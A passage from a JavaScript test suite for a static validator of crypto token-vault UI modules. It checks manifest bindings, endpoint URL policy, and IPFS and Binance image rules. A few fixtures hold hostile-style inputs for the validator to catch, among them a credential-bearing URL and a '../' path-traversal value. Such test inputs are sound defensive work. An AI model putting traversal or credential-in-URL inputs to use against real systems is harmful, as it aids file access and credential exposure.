  fs.writeFileSync(path.join(threeVaultDir, "scene", "Scene.tsx"), `import { OrbitControls } from "@react-three/drei";\nimport { EffectComposer } from "@react-three/postprocessing";\nimport { Color } from "three";\nimport shader from "../shaders/test.frag";\nimport fontUrl from "../assets/local.ttf";\nexport function Scene(){ return <><mesh data-shader={shader} data-font={fontUrl} data-color={new Color().getHex()} /><OrbitControls /><EffectComposer /></>; }\n`);
  fs.writeFileSync(path.join(threeVaultDir, "shaders", "test.frag"), "void main(){ gl_FragColor = vec4(1.0); }\n");
  fs.writeFileSync(path.join(threeVaultDir, "assets", "local.ttf"), "fixture-font");
  const miniAppThreeCheck = runVaultCheck(miniAppThreeSlug, { silent: true });
  assert.equal(miniAppThreeCheck.issues.filter((item) => item.severity === "blocking" && item.ruleId !== "preview-registration/missing-vault-module").length, 0, JSON.stringify(miniAppThreeCheck, null, 2));
  passed.push("three-r3f-v1 allows nested TSX, shader, font, and standard packages");
  assertRule("three-r3f-v1 emits manual review metadata", miniAppThreeCheck, "manual-review/mini-app-3d", "warning");
  fs.writeFileSync(path.join(threeVaultDir, "assets", "unused.png"), "unused");
  assertRule("three-r3f-v1 blocks unreferenced resources", runVaultCheck(miniAppThreeSlug, { silent: true }), "capability-assets/unreferenced-file", "blocking");

  const non7777TestTokenSlug = `${FIXTURE_PREFIX}-non-allowed-suffix-test-token`;
  writeVault(non7777TestTokenSlug, {
    manifest: baseManifest({
      match: {
        bindings: [{ chainId: 56, factoryAddress: FACTORY, tokenAddresses: [NON_7777_TOKEN] }],
      },
    }),
  });
  assertRule("manifest test tokens must end in 7777 or 8888", runVaultCheck(non7777TestTokenSlug, { silent: true }), "manifest-binding/invalid-test-token-suffix", "blocking");

  const suffix8888TestTokenSlug = `${FIXTURE_PREFIX}-suffix-8888-test-token`;
  writeVault(suffix8888TestTokenSlug, {
    manifest: baseManifest({
      match: {
        bindings: [{ chainId: 56, factoryAddress: FACTORY, tokenAddresses: [TOKEN_8888] }],
      },
    }),
  });
  assertNoRule("8888 manifest test tokens pass suffix validation", runVaultCheck(suffix8888TestTokenSlug, { silent: true }), "manifest-binding/invalid-test-token-suffix", "blocking");

  const missingTestTokenSlug = `${FIXTURE_PREFIX}-missing-test-token`;
  writeVault(missingTestTokenSlug, {
    manifest: baseManifest({
      match: {
        bindings: [{ chainId: 56, factoryAddress: FACTORY }],
      },
    }),
  });
  assertRule("factory bindings must declare a manifest test token", runVaultCheck(missingTestTokenSlug, { silent: true }), "manifest-binding/missing-test-token", "blocking");

  const partialTestTokenSlug = `${FIXTURE_PREFIX}-partial-test-token`;
  writeVault(partialTestTokenSlug, {
    manifest: baseManifest({
      match: {
        bindings: [
          { chainId: 56, factoryAddress: FACTORY, tokenAddresses: [TOKEN] },
          { chainId: 97, factoryAddress: FACTORY },
        ],
      },
    }),
  });
  assertNoRule("one manifest test token can cover a multi-binding manifest", runVaultCheck(partialTestTokenSlug, { silent: true }), "manifest-binding/missing-test-token", "blocking");

  const invalidTxButtonStateSlug = `${FIXTURE_PREFIX}-invalid-tx-state`;
  writeVault(invalidTxButtonStateSlug, {
    component: `"use client";

import { useState } from "react";
import type { VaultComponentProps } from "@/src/sdk";
import { readTaxVaultHostContext, useFlapSdk } from "@/src/sdk";
import { Alert, StatusBadge, type TxButtonState } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { context, i18n } = useFlapSdk();
  const host = readTaxVaultHostContext(context.host);
  const riskLevel = host.vaultInfo?.riskLevel ?? host.taxInfo?.vaultInfo?.riskLevel;
  const riskLabel = riskLevel === null ? i18n.t("risk.missing") : i18n.t("risk.ready");
  const riskTone = riskLevel === null ? "danger" : "neutral";
  const [txState, setTxState] = useState<TxButtonState>("idle");
  function run() {
    setTxState("pending");
    return txState;
  }
  return (
    <div>
      {riskLevel === null ? <Alert tone="danger">{i18n.t("risk.missing")}</Alert> : null}
      <StatusBadge tone={riskTone}>{riskLabel}</StatusBadge>
      <button onClick={run}>{i18n.t("title")}</button>
    </div>
  );
}
`,
    i18n: { en: { title: "Selftest", "risk.missing": "Risk unavailable", "risk.ready": "Risk ready" } },
  });
  assertRule("invalid TxButtonState setter values are blocked", runVaultCheck(invalidTxButtonStateSlug, { silent: true }), "ui/invalid-tx-button-state", "blocking");

  const placeholderTokenSlug = `${FIXTURE_PREFIX}-placeholder-token`;
  writeVault(placeholderTokenSlug, {
    manifest: baseManifest({
      match: {
        bindings: [{ chainId: 56, factoryAddress: FACTORY, tokenAddresses: [PLACEHOLDER_TOKEN] }],
      },
    }),
  });
  assertRule("template placeholder token bindings are blocked", runVaultCheck(placeholderTokenSlug, { silent: true }), "manifest-binding/placeholder-address", "blocking");

  assert.throws(() =>
    selectE2EBinding({
      match: {
        bindings: [{ chainId: 56, factoryAddress: FACTORY, tokenAddresses: [PLACEHOLDER_TOKEN] }],
      },
    }),
  );
  passed.push("vault:e2e selection rejects placeholder test tokens");

  assert.throws(() =>
    selectE2EBinding({
      match: {
        bindings: [{ chainId: 56, factoryAddress: FACTORY, tokenAddresses: [NON_7777_TOKEN] }],
      },
    }),
  );
  passed.push("vault:e2e selection rejects non-7777/8888 test tokens");

  assert.equal(
    selectE2EBinding({
      match: {
        bindings: [{ chainId: 56, factoryAddress: FACTORY, tokenAddresses: [TOKEN_8888] }],
      },
    }).tokenAddress,
    TOKEN_8888,
  );
  passed.push("vault:e2e selection accepts 8888 test tokens");

  assert.equal(
    selectE2EBinding(baseManifest({ mode: "mini-app", match: { bindings: [{ chainId: 56, tokenAddresses: [STANDARD_MINI_APP_PREVIEW_TOKEN] }] } })).tokenAddress,
    STANDARD_MINI_APP_PREVIEW_TOKEN,
  );
  passed.push("vault:e2e uses the deployed standard Mini App preview token from the manifest");

  const robinhoodToken = "0xdb1b738d084dc482eb94f3697dd452862e6c7777";
  const robinhoodBinding = selectE2EBinding({
    match: {
      bindings: [{ chainId: 4663, factoryAddress: FACTORY, tokenAddresses: [robinhoodToken] }],
    },
  });
  assert.equal(robinhoodBinding.tokenAddress, robinhoodToken);
  assert.equal(robinhoodBinding.tokenPolicy, "robinhood-mainnet");
  passed.push("vault:e2e selection accepts Robinhood mainnet test tokens");

  const robinhoodTestnetToken = "0x15ce0f69e0323aba1de95ff0c53a1a3ccf2d7777";
  const robinhoodTestnetBinding = selectE2EBinding({
    match: {
      bindings: [{ chainId: 46630, tokenAddresses: [robinhoodTestnetToken] }],
    },
  });
  assert.equal(robinhoodTestnetBinding.tokenAddress, robinhoodTestnetToken);
  assert.equal(robinhoodTestnetBinding.tokenPolicy, "robinhood-testnet");
  passed.push("vault:e2e selection accepts Robinhood Testnet token-scoped proof");

  const invalidErc20TokenSlug = `${FIXTURE_PREFIX}-invalid-erc20-token`;
  createdFolderNames.push(invalidErc20TokenSlug);
  execFileSync(process.execPath, ["scripts/vault-scaffold.mjs", invalidErc20TokenSlug, "--chain", "56", "--factory", FACTORY, "--token", TOKEN, "--locales", "en"], {
    cwd: ROOT,
    stdio: "pipe",
  });
  const invalidErc20ManifestPath = path.join(ROOT, "src", "vaults", invalidErc20TokenSlug, "manifest.json");
  const invalidErc20Manifest = JSON.parse(fs.readFileSync(invalidErc20ManifestPath, "utf8"));
  invalidErc20Manifest.match.bindings[0].tokenAddresses = [NON_ERC20_TOKEN];
  fs.writeFileSync(invalidErc20ManifestPath, `${JSON.stringify(invalidErc20Manifest, null, 2)}\n`);
  assertRule(
    "vault:check blocks syntactically valid but undeployed ERC20 token addresses",
    await runVaultCheckWithTokenContracts(invalidErc20TokenSlug, { silent: true }),
    "manifest-binding/invalid-erc20-token",
    "blocking",
  );

  const shortLocaleSlug = `${FIXTURE_PREFIX}-short-locale`;
  writeVault(shortLocaleSlug, {
    manifest: baseManifest({ i18n: ["e", "en"] }),
    i18n: { e: { title: "Selftest" }, en: { title: "Selftest" } },
  });
  assertRule("single-character manifest locales are blocked like the JSON schema", runVaultCheck(shortLocaleSlug, { silent: true }), "i18n-policy/manifest-locales", "blocking");

  const vaultOnlySlug = `${FIXTURE_PREFIX}-vault-only`;
  writeVault(vaultOnlySlug, {
    manifest: baseManifest({
      match: {
        bindings: [{ chainId: 56, vaultAddresses: [VAULT], tokenAddresses: [TOKEN] }],
      },
    }),
  });
  const vaultOnlyCheck = runVaultCheck(vaultOnlySlug, { silent: true });
  assert.equal(vaultOnlyCheck.issues.some((item) => item.ruleId === "manifest-binding/missing-binding-target"), false);
  assert.equal(vaultOnlyCheck.issues.some((item) => item.ruleId === "manifest-binding/invalid-vault-address-list"), false);
  assert.equal(vaultOnlyCheck.issues.some((item) => item.ruleId === "manifest-binding/invalid-token-address-list"), false);
  passed.push("single-Vault bindings without factory are allowed");

  const zeroFactorySlug = `${FIXTURE_PREFIX}-zero-factory`;
  writeVault(zeroFactorySlug, {
    manifest: baseManifest({
      match: {
        bindings: [{ chainId: 56, factoryAddress: ZERO_ADDRESS }],
      },
    }),
  });
  assertRule("zero factory bindings are blocked", runVaultCheck(zeroFactorySlug, { silent: true }), "manifest-binding/zero-factory-address", "blocking");

  const placeholderFactorySlug = `${FIXTURE_PREFIX}-placeholder-factory`;
  writeVault(placeholderFactorySlug, {
    manifest: baseManifest({
      match: {
        bindings: [{ chainId: 56, factoryAddress: PLACEHOLDER_FACTORY }],
      },
    }),
  });
  assertRule("template placeholder factory bindings are blocked", runVaultCheck(placeholderFactorySlug, { silent: true }), "manifest-binding/placeholder-address", "blocking");

  const missingTargetSlug = `${FIXTURE_PREFIX}-missing-target`;
  writeVault(missingTargetSlug, {
    manifest: baseManifest({
      match: {
        bindings: [{ chainId: 56 }],
      },
    }),
  });
  assertRule("bindings without factory, Vault, or token target are blocked", runVaultCheck(missingTargetSlug, { silent: true }), "manifest-binding/missing-binding-target", "blocking");

  const tokenOnlySlug = `${FIXTURE_PREFIX}-token-only`;
  writeVault(tokenOnlySlug, {
    manifest: baseManifest({
      match: {
        bindings: [{ chainId: 56, tokenAddresses: [TOKEN, SECOND_TOKEN] }],
      },
    }),
  });
  const tokenOnlyCheck = runVaultCheck(tokenOnlySlug, { silent: true });
  assert.equal(tokenOnlyCheck.issues.some((item) => item.ruleId === "manifest-binding/missing-binding-target"), false);
  assert.equal(tokenOnlyCheck.issues.some((item) => item.ruleId === "manifest-binding/invalid-vault-address-list"), false);
  assert.equal(tokenOnlyCheck.issues.some((item) => item.ruleId === "manifest-binding/invalid-token-address-list"), false);
  passed.push("no-factory token-only bindings may contain multiple token addresses");

  const mixedTargetSlug = `${FIXTURE_PREFIX}-mixed-target`;
  writeVault(mixedTargetSlug, {
    manifest: baseManifest({
      match: {
        bindings: [{ chainId: 56, factoryAddress: FACTORY, vaultAddresses: [VAULT] }],
      },
    }),
  });
  assertRule("bindings cannot mix factory and Vault targets", runVaultCheck(mixedTargetSlug, { silent: true }), "manifest-binding/mixed-binding-target", "blocking");

  const mixedChainScopeSlug = `${FIXTURE_PREFIX}-mixed-chain-scope`;
  writeVault(mixedChainScopeSlug, {
    manifest: baseManifest({
      match: {
        bindings: [
          { chainId: 56, factoryAddress: FACTORY },
          { chainId: 56, tokenAddresses: [TOKEN] },
        ],
      },
    }),
  });
  assertRule("factory and no-factory bindings cannot share one chain", runVaultCheck(mixedChainScopeSlug, { silent: true }), "manifest-binding/mixed-chain-scope", "blocking");

  const duplicateBindingSlug = `${FIXTURE_PREFIX}-duplicate-binding`;
  writeVault(duplicateBindingSlug, {
    manifest: baseManifest({
      match: {
        bindings: [
          { chainId: 56, factoryAddress: FACTORY },
          { chainId: 56, factoryAddress: FACTORY.toLowerCase() },
        ],
      },
    }),
  });
  assertRule("duplicate chain and factory bindings are blocked", runVaultCheck(duplicateBindingSlug, { silent: true }), "manifest-binding/duplicate-binding", "blocking");

  const duplicateVaultBindingSlug = `${FIXTURE_PREFIX}-duplicate-vault-binding`;
  writeVault(duplicateVaultBindingSlug, {
    manifest: baseManifest({
      match: {
        bindings: [
          { chainId: 56, vaultAddresses: [VAULT] },
          { chainId: 56, vaultAddresses: [VAULT.toLowerCase()] },
        ],
      },
    }),
  });
  assertRule("duplicate chain and Vault bindings are blocked", runVaultCheck(duplicateVaultBindingSlug, { silent: true }), "manifest-binding/duplicate-binding", "blocking");

  const duplicateTokenOnlyBindingSlug = `${FIXTURE_PREFIX}-duplicate-token-binding`;
  writeVault(duplicateTokenOnlyBindingSlug, {
    manifest: baseManifest({
      match: {
        bindings: [
          { chainId: 56, tokenAddresses: [TOKEN] },
          { chainId: 56, tokenAddresses: [TOKEN.toLowerCase()] },
        ],
      },
    }),
  });
  assertRule("duplicate chain and token-only bindings are blocked", runVaultCheck(duplicateTokenOnlyBindingSlug, { silent: true }), "manifest-binding/duplicate-binding", "blocking");

  const duplicateAddressSlug = `${FIXTURE_PREFIX}-duplicate-address`;
  writeVault(duplicateAddressSlug, {
    manifest: baseManifest({
      match: {
        bindings: [{ chainId: 56, factoryAddress: FACTORY, tokenAddresses: [TOKEN, TOKEN.toLowerCase()] }],
      },
    }),
  });
  assertRule("duplicate binding-scoped addresses are blocked", runVaultCheck(duplicateAddressSlug, { silent: true }), "manifest-binding/duplicate-address", "blocking");

  const multiTokenVaultSlug = `${FIXTURE_PREFIX}-multi-token-vault`;
  writeVault(multiTokenVaultSlug, {
    manifest: baseManifest({
      match: {
        bindings: [{ chainId: 56, vaultAddresses: [VAULT], tokenAddresses: [TOKEN, SECOND_TOKEN] }],
      },
    }),
  });
  const multiTokenVaultCheck = runVaultCheck(multiTokenVaultSlug, { silent: true });
  assert.equal(multiTokenVaultCheck.issues.some((item) => item.ruleId === "manifest-binding/invalid-token-address-list"), false);
  passed.push("no-factory single-Vault bindings may contain multiple token addresses");

  const externalContractManifestSlug = `${FIXTURE_PREFIX}-external-contract-manifest`;
  writeVault(externalContractManifestSlug, {
    manifest: baseManifest({
      match: {
        bindings: [
          {
            chainId: 56,
            factoryAddress: FACTORY,
            externalContracts: [{ address: EXTERNAL_CONTRACT, label: "Reward distributor" }],
          },
        ],
      },
    }),
  });
  const externalContractManifestCheck = runVaultCheck(externalContractManifestSlug, { silent: true });
  assert.equal(externalContractManifestCheck.issues.some((item) => item.ruleId === "manifest-binding/invalid-external-contract-list"), false);
  assert.equal(externalContractManifestCheck.issues.some((item) => item.ruleId === "manifest-binding/invalid-external-contract-entry"), false);
  passed.push("binding-level externalContracts declarations are allowed");

  const invalidExternalContractSlug = `${FIXTURE_PREFIX}-invalid-external-contract`;
  writeVault(invalidExternalContractSlug, {
    manifest: baseManifest({
      match: {
        bindings: [{ chainId: 56, factoryAddress: FACTORY, externalContracts: [{ address: EXTERNAL_CONTRACT }] }],
      },
    }),
  });
  assertRule("external contract declarations require labels", runVaultCheck(invalidExternalContractSlug, { silent: true }), "manifest-binding/invalid-external-contract-entry", "blocking");

  const globalTokenPolicySlug = `${FIXTURE_PREFIX}-global-token-policy`;
  writeVault(globalTokenPolicySlug, {
    manifest: baseManifest({
      tokenAddresses: [TOKEN],
    }),
  });
  assertRule(
    "global tokenAddresses remain blocked",
    runVaultCheck(globalTokenPolicySlug, { silent: true }),
    "manifest-binding/ca-policy-not-in-manifest",
    "blocking",
  );

  const endpointSlug = `${FIXTURE_PREFIX}-endpoint`;
  writeVault(endpointSlug, {
    manifest: baseManifest({
      endpoints: { endpoint: "https://api.example.com/proof" },
    }),
  });
  assertRule("endpoint declarations must be string or string[]", runVaultCheck(endpointSlug, { silent: true }), "endpoint-policy/invalid-endpoints", "blocking");

  const endpointHttpsSlug = `${FIXTURE_PREFIX}-endpoint-http`;
  writeVault(endpointHttpsSlug, {
    manifest: baseManifest({
      endpoints: "http://api.example.com/proof",
    }),
  });
  assertRule("endpoint declarations must still be https", runVaultCheck(endpointHttpsSlug, { silent: true }), "endpoint-policy/https-required", "blocking");

  const endpointCredentialSlug = `${FIXTURE_PREFIX}-endpoint-credential`;
  writeVault(endpointCredentialSlug, {
    manifest: baseManifest({
      endpoints: "https://user:pass@api.example.com/proof",
    }),
  });
  assertRule("endpoint declarations must not include credentials", runVaultCheck(endpointCredentialSlug, { silent: true }), "endpoint-policy/no-credentials", "blocking");

  const endpointPrefixSlug = `${FIXTURE_PREFIX}-endpoint-prefix`;
  writeVault(endpointPrefixSlug, {
    manifest: baseManifest({
      endpoints: "https://api.example.com/proof",
    }),
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  const endpoint = "https://api.example.com/proofish";
  void endpoint;
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  assertRule("endpoint declaration does not allow unsafe prefix matches", runVaultCheck(endpointPrefixSlug, { silent: true }), "endpoint-policy/undeclared-url", "blocking");

  const declaredNonFetchUrlSlug = `${FIXTURE_PREFIX}-endpoint-non-fetch`;
  writeVault(declaredNonFetchUrlSlug, {
    manifest: baseManifest({
      endpoints: "https://api.example.com/proof",
    }),
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  const ordinaryUrl = "https://api.example.com/proof";
  void ordinaryUrl;
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  assertRule(
    "manifest endpoints do not authorize URL literals outside direct static fetch arguments",
    runVaultCheck(declaredNonFetchUrlSlug, { silent: true }),
    "endpoint-policy/undeclared-url",
    "blocking",
  );

  const commentedUrlSlug = `${FIXTURE_PREFIX}-commented-url`;
  writeVault(commentedUrlSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

// See https://docs.viem.sh for reference only.
/* Reference URL: https://api.example.com/commented */
export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  assertNoRule("comment-only URLs do not require manifest endpoint declarations", runVaultCheck(commentedUrlSlug, { silent: true }), "endpoint-policy/undeclared-url", "blocking");

  const allowedIpfsImageSlug = `${FIXTURE_PREFIX}-ipfs-image`;
  writeVault(allowedIpfsImageSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { IpfsImage } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return (
    <div>
      <IpfsImage cid="bafkreicllrojftwdwi7gukkpydxkimru55isnrngj5ggyuy2zbbqvmfyiq" alt="" />
      {i18n.t("title")}
    </div>
  );
}
`,
  });
  const allowedIpfsImageCheck = runVaultCheck(allowedIpfsImageSlug, { silent: true });
  assertNoRule("IpfsImage CIDs do not require endpoint declarations", allowedIpfsImageCheck, "endpoint-policy/undeclared-url", "blocking");
  assertNoRule("IpfsImage CIDs are not remote-media violations", allowedIpfsImageCheck, "media-policy/remote-media", "blocking");
  assertNoRule("valid IpfsImage CIDs pass static CID validation", allowedIpfsImageCheck, "media-policy/invalid-ipfs-image-cid", "blocking");

  const allowedNftMetadataImageSlug = `${FIXTURE_PREFIX}-nft-metadata-image`;
  writeVault(allowedNftMetadataImageSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { NftMetadataImage } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const sdk = useFlapSdk();
  return <NftMetadataImage tokenId={1n} alt={sdk.i18n.t("title")} />;
}
`,
  });
  const allowedNftMetadataImageCheck = runVaultCheck(allowedNftMetadataImageSlug, { silent: true });
  assertNoRule("NftMetadataImage does not require developer endpoint declarations", allowedNftMetadataImageCheck, "endpoint-policy/undeclared-url", "blocking");
  assertNoRule("NftMetadataImage accepts controlled runtime props", allowedNftMetadataImageCheck, "media-policy/invalid-nft-metadata-image", "blocking");

  const invalidNftMetadataImageSlug = `${FIXTURE_PREFIX}-nft-metadata-invalid`;
  writeVault(invalidNftMetadataImageSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { NftMetadataImage } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const sdk = useFlapSdk();
  return <NftMetadataImage nftAddress={sdk.context.tokenAddress} tokenId={1n} tokenURI="https://metadata.example/1.json" alt={sdk.i18n.t("title")} />;
}
`,
  });
  assertRule(
    "NftMetadataImage blocks caller-supplied tokenURI and NFT address",
    runVaultCheck(invalidNftMetadataImageSlug, { silent: true }),
    "media-policy/invalid-nft-metadata-image",
    "blocking",
  );

  const invalidNftMetadataAddressSlug = `${FIXTURE_PREFIX}-nft-metadata-caller-address`;
  writeVault(invalidNftMetadataAddressSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { NftMetadataImage } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const sdk = useFlapSdk();
  return <NftMetadataImage sdk={sdk} nftAddress={sdk.context.tokenAddress} tokenId={1n} alt={sdk.i18n.t("title")} />;
}
`,
  });
  assertRule(
    "NftMetadataImage rejects caller-supplied SDK and NFT addresses",
    runVaultCheck(invalidNftMetadataAddressSlug, { silent: true }),
    "media-policy/invalid-nft-metadata-image",
    "blocking",
  );

  const dynamicIpfsImageSlug = `${FIXTURE_PREFIX}-ipfs-dyn`;
  writeVault(dynamicIpfsImageSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { IpfsImage } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  const tokenId = 7n;
  return (
    <div>
      <IpfsImage
        cid="bafybeigdyrzt5sfp7udm7hu76ovxpcjz5j4bsslxq3whncw3qyq2wejvfy"
        path={tokenId.toString() + ".png"}
        validationPath="1.png"
        alt=""
      />
      {i18n.t("title")}
    </div>
  );
}
`,
  });
  const dynamicIpfsImageCheck = runVaultCheck(dynamicIpfsImageSlug, { silent: true });
  assertNoRule("IpfsImage accepts dynamic paths with a static validation sample", dynamicIpfsImageCheck, "media-policy/invalid-ipfs-image-path", "blocking");

  const missingValidationPathSlug = `${FIXTURE_PREFIX}-ipfs-no-proof`;
  writeVault(missingValidationPathSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { IpfsImage } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  const tokenId = 7n;
  return <IpfsImage cid="bafybeigdyrzt5sfp7udm7hu76ovxpcjz5j4bsslxq3whncw3qyq2wejvfy" path={tokenId.toString()} alt={i18n.t("title")} />;
}
`,
  });
  assertRule(
    "IpfsImage dynamic paths require a static validation sample",
    runVaultCheck(missingValidationPathSlug, { silent: true }),
    "media-policy/invalid-ipfs-image-path",
    "blocking",
  );

  const unsafeValidationPathSlug = `${FIXTURE_PREFIX}-ipfs-bad-proof`;
  writeVault(unsafeValidationPathSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { IpfsImage } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  const tokenId = 7n;
  return <IpfsImage cid="bafybeigdyrzt5sfp7udm7hu76ovxpcjz5j4bsslxq3whncw3qyq2wejvfy" path={tokenId.toString()} validationPath="../1.png" alt={i18n.t("title")} />;
}
`,
  });
  assertRule(
    "IpfsImage rejects traversal in validationPath",
    runVaultCheck(unsafeValidationPathSlug, { silent: true }),
    "media-policy/invalid-ipfs-image-path",
    "blocking",
  );

  const allowedIpfsBackgroundSlug = `${FIXTURE_PREFIX}-ipfs-background`;
  writeVault(allowedIpfsBackgroundSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { IpfsBackground } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return (
    <div className="relative">
      <IpfsBackground cid="bafkreicllrojftwdwi7gukkpydxkimru55isnrngj5ggyuy2zbbqvmfyiq" />
      {i18n.t("title")}
    </div>
  );
}
`,
  });
  const allowedIpfsBackgroundCheck = runVaultCheck(allowedIpfsBackgroundSlug, { silent: true });
  assertNoRule("IpfsBackground CIDs do not require endpoint declarations", allowedIpfsBackgroundCheck, "endpoint-policy/undeclared-url", "blocking");
  assertNoRule("IpfsBackground CIDs are not remote-media violations", allowedIpfsBackgroundCheck, "media-policy/remote-media", "blocking");
  assertNoRule("valid IpfsBackground CIDs pass static CID validation", allowedIpfsBackgroundCheck, "media-policy/invalid-ipfs-image-cid", "blocking");

  const invalidIpfsCidSlug = `${FIXTURE_PREFIX}-ipfs-image-invalid-cid`;
  writeVault(invalidIpfsCidSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { IpfsImage } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return (
    <div>
      <IpfsImage cid="https://flap.mypinata.cloud/ipfs/bafkreicllrojftwdwi7gukkpydxkimru55isnrngj5ggyuy2zbbqvmfyiq" alt="" />
      {i18n.t("title")}
    </div>
  );
}
`,
  });
  assertRule("IpfsImage rejects URL values in cid", runVaultCheck(invalidIpfsCidSlug, { silent: true }), "media-policy/invalid-ipfs-image-cid", "blocking");

  const directIpfsImageUrlSlug = `${FIXTURE_PREFIX}-ipfs-image-direct-url`;
  writeVault(directIpfsImageUrlSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return (
    <div>
      <img src="https://flap.mypinata.cloud/ipfs/bafkreicllrojftwdwi7gukkpydxkimru55isnrngj5ggyuy2zbbqvmfyiq" alt="" />
      {i18n.t("title")}
    </div>
  );
}
`,
  });
  assertRule("direct Flap gateway image URLs remain blocked", runVaultCheck(directIpfsImageUrlSlug, { silent: true }), "media-policy/remote-media", "blocking");

  const allowedBinanceImageSlug = `${FIXTURE_PREFIX}-binance-image`;
  writeVault(allowedBinanceImageSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { BinanceImage as AllowedImage } from "@/src/ui";

const logoUrl = "https://bin.bnbstatic.com/another/catalog/gmeb.png?size=96";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return (
    <div>
      <AllowedImage src={logoUrl} alt={i18n.t("image.alt")} fallback={i18n.t("image.fallback")} />
      {i18n.t("title")}
    </div>
  );
}
`,
    i18n: { en: { title: "Selftest", image: { alt: "Logo", fallback: "No logo" } } },
  });
  const allowedBinanceImageCheck = runVaultCheck(allowedBinanceImageSlug, { silent: true });
  assertNoRule("BinanceImage accepts any path on the exact Binance static host", allowedBinanceImageCheck, "media-policy/invalid-binance-image", "blocking");
  assertNoRule("BinanceImage URLs do not require manifest endpoint declarations", allowedBinanceImageCheck, "endpoint-policy/undeclared-url", "blocking");
  assertNoRule("BinanceImage is not treated as uncontrolled remote media", allowedBinanceImageCheck, "media-policy/remote-media", "blocking");

  const dynamicBinanceImageSlug = `${FIXTURE_PREFIX}-binance-image-dynamic`;
  writeVault(dynamicBinanceImageSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { BinanceImage } from "@/src/ui";

export default function SelftestVault({ context }: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  const apiImageUrl = context.tokenImageUrl;
  return <BinanceImage src={apiImageUrl} alt={i18n.t("image.alt")} />;
}
`,
    i18n: { en: { title: "Selftest", image: { alt: "Logo" } } },
  });
  assertNoRule(
    "BinanceImage accepts API-provided dynamic image URLs for runtime host validation",
    runVaultCheck(dynamicBinanceImageSlug, { silent: true }),
    "media-policy/invalid-binance-image",
    "blocking",
  );

  const invalidBinanceImageSlug = `${FIXTURE_PREFIX}-binance-image-invalid`;
  writeVault(invalidBinanceImageSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { BinanceImage } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return <BinanceImage src="https://cdn.bin.bnbstatic.com/logo.png" alt={i18n.t("image.alt")} />;
}
`,
    i18n: { en: { title: "Selftest", image: { alt: "Logo" } } },
  });
  assertRule(
    "BinanceImage rejects subdomains instead of widening the hostname boundary",
    runVaultCheck(invalidBinanceImageSlug, { silent: true }),
    "media-policy/invalid-binance-image",
    "blocking",
  );

  const shadowedBinanceImageSlug = `${FIXTURE_PREFIX}-binance-image-shadow`;
  writeVault(shadowedBinanceImageSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { BinanceImage as AllowedImage } from "@/src/ui";

export default function SelftestVault({ context }: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  const AllowedImage = ({ src, alt }: { src?: string; alt: string }) => <img src={src} alt={alt} />;
  return <AllowedImage src={context.tokenImageUrl} alt={i18n.t("image.alt")} />;
}
`,
    i18n: { en: { title: "Selftest", image: { alt: "Logo" } } },
  });
  assertRule(
    "a local component cannot shadow an imported BinanceImage alias",
    runVaultCheck(shadowedBinanceImageSlug, { silent: true }),
    "media-policy/invalid-binance-image",
    "blocking",
  );

  const directBinanceImgSlug = `${FIXTURE_PREFIX}-binance-native-img`;
  writeVault(directBinanceImgSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
